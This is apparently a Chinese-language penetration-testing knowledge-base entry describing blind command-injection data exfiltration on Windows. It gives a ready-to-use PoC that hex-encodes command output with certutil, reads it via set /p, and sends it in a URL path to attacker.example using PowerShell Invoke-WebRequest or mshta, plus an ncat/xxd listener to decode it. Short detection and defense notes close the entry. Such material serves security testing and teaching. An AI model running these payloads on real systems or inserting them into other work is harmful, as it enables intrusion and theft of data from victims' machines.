---
id: web-generic-command-injection-blind-exfil-windows-http-invoke-webrequest
title: Windows 盲命令注入 HTTP 外带：certutil -encodehex 转 hex 并 set /p 读入，PowerShell Invoke-WebRequest（或 mshta）把数据放进 URL 路径，攻击端 ncat 取 GET 路径 xxd -r -p 还原
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-windows-http-url-path-exfil
tags:
- command-injection
- blind
- exfiltration
- http
- powershell
- windows
- certutil
- ncat
- oob
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:28+08:00'
  notes: 已对照原文与图 13 核对 certutil -f -encodehex + set /p + Invoke-WebRequest(mshta) 与 ncat 取 GET 路径还原流程。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-windows-http-invoke-webrequest/
draft: false
kb_aliases:
- Invoke-WebRequest 外带
- Windows 盲注 HTTP 外带
- certutil -encodehex URL 路径 Exfil
- mshta URL 外带
- set /p 读取 hex 发起请求
- ncat 抓 GET 路径还原
---

## 一句话结论

Windows 目标只有盲命令注入、没有 wget/curl 时，可在 cmd 里用 `certutil -f -encodehex` 把命令输出转成 hex 文本，`set /p` 读进变量后拼出 `http://<攻击者>:9000/<hex>`，再用 PowerShell `Invoke-WebRequest`（PowerShell 不可用时改用 `mshta`）发出请求，数据就落在 URL 路径里；攻击者用 `ncat -lvp 9000` 监听，把收到的 GET 请求行去斜杠、取第二段，`xxd -r -p` 还原输出。

## 原理

- `ipconfig > temp` 先把命令输出落盘；`certutil -f -encodehex temp output.hex 12` 把文件转成 hex 编码文本；`set /p MYVAR=<output.hex` 用 cmd 内建命令读取该 hex 文本到环境变量（只读第一行，因此输出需是一行 hex）。
- `set FINAL="http://<攻击者>:9000/!MYVAR!"` 把 hex 数据拼进 URL 路径；`powershell Invoke-WebRequest !FINAL!` 发起 HTTP GET。若 PowerShell 不可用，`mshta !Final!` 也会打开该 URL 从而把请求发出。
- 攻击端 `ncat -lvp 9000` 打印请求行 `GET /<hex> HTTP/1.1`；`grep -i get` 筛出请求行，`tr -d '/'` 去掉斜杠，`cut -d ' ' -f2` 取中间字段即 hex 串，加 `0x` 前缀交给 `xxd -r -p` 还原为原始文本。
- 为什么用 URL 路径：路径只能含合法 URL 字符，hex 只含 `[0-9a-f]` 无需转义；请求行由受害者主动发到攻击者端口，不依赖页面回显或命令回显，也不依赖目标能回连其他端口。
- 限制：URL 长度受限（视客户端/服务端，通常 2KB~8KB），大输出需分多次请求或分段；hex 会让体积翻倍；PowerShell 被禁时靠 mshta。

## 触发条件

- 存在盲 Windows 命令注入，可执行 cmd 内建（`certutil`、`set /p`）并能调用 `powershell Invoke-WebRequest` 或 `mshta`。
- 目标可出站 HTTP 到攻击者的监听端口（示例 9000），中间无强制代理拦截明文 http。
- 攻击者能起 TCP 监听并看到请求行（ncat/nc）。

## 利用步骤

1. 攻击者侧：`ncat -lvp 9000` 监听（或 nc）。
2. 注入一条 `cmd /v /c "..."`：命令输出重定向到 temp → `certutil -f -encodehex temp output.hex 12` → `set /p MYVAR=<output.hex` → `set FINAL="http://<攻击者>:9000/!MYVAR!"` → `powershell Invoke-WebRequest !FINAL!`（或 `mshta !FINAL!`）。
3. 在 ncat 输出里找到 `GET /<hex> HTTP/1.1`，用 `echo "0x$(...) | xxd -r -p` 还原。
4. 输出较大时，把 hex 切段分多次请求（每次换路径前缀/编号）再拼接还原。

## PoC

```bat
:: 注入命令：certutil 把 ipconfig 输出转 hex → set /p 读入 → 拼进 URL → Invoke-WebRequest
cmd /v /c "ipconfig > temp && certutil -f -encodehex temp output.hex 12 && set /p MYVAR=<output.hex && set FINAL="http://attacker.example:9000/!MYVAR!" && powershell Invoke-WebRequest !FINAL!"

:: PowerShell 不可用时用 mshta 发请求
cmd /v /c "... && set FINAL="http://attacker.example:9000/!MYVAR!" && mshta !FINAL!"
```

```bash
# 攻击者侧：监听并解析 GET 路径里的 hex
echo "0x$(ncat -lvp 9000 | grep -i get | tr -d '/' | cut -d ' ' -f2)" | xxd -r -p
```

说明：仅用于授权测试；`attacker.example` 换成自己的监听主机。

## 变体与关联

- 同通道 Linux 版：[[web-generic-command-injection-blind-exfil-wget]]（`wget --header="EVIL:$(cat file)"`、`--post-data`、`--post-file`）、[[web-generic-command-injection-curl-url-option-injection-f-upload-file]]（`curl -F name=@/file` 外带）。
- 其他通道：[[web-generic-command-injection-blind-exfil-netcat]]、[[web-generic-command-injection-blind-exfil-telnet]]、[[web-generic-command-injection-blind-exfil-smb-net-use-copy]]、[[web-generic-command-injection-blind-exfil-dns-numbered-chunks]]。
- 变体：`Invoke-WebRequest -Uri ...` 可换 `System.Net.WebClient`、`curl.exe`（Win10+）、`mshta`；数据放路径片段而非查询串，避免 `?`/`&` 被拆。
- 边界：URL 长度上限、PowerShell/mshta 被应用控制（AppLocker）拦截、出站 HTTP 被代理阻断时失效。

## 检测与防御

- 检测：`cmd /v /c` 命令行中出现 `certutil -f -encodehex`、`set /p`、`Invoke-WebRequest`/`mshta`；Web 代理/防火墙日志中出现对陌生地址的长 hex 路径请求；进程树中 `cmd → certutil → powershell/mshta`。
- 防御：修复命令注入（参数化）；限制可执行 PowerShell/mshta/certutil；出站 HTTP 走代理并审计异常长 URL；对主机命令行做日志与告警。
